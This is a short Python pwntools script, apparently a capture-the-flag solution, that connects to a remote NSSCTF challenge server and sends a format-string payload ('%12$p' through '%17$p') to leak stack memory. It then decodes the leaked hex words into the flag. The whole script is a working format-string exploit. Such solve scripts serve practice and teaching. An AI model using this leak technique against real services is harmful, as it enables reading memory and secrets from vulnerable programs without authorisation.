from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn', '29542')

def reverse_two_chars(hex_str):
    # 判断是不是bytes类型
    if isinstance(hex_str, bytes):
        hex_str = hex_str.decode('utf-8').rstrip("\n")
    # 如果长度是奇数
    if len(hex_str) % 2 != 0:
        hex_str = '0' + hex_str
    grouped = [hex_str[i: i + 2] for i in range(0, len(hex_str), 2)]
    reversed_group = grouped[::-1]
    reversed_str = ''.join(reversed_group)
    byte_data = bytes.fromhex(reversed_str)
    res_str = byte_data.decode('utf-8')
    return res_str

payload =  b"%12$p%13$p%14$p%15$p%16$p%17$p"
p.sendlineafter(b'service\n', payload)
flag = p.recvline()
flag = flag.split(b'0x')
for i in range(1, 7):
    print(reverse_two_chars(flag[i]), end = "")
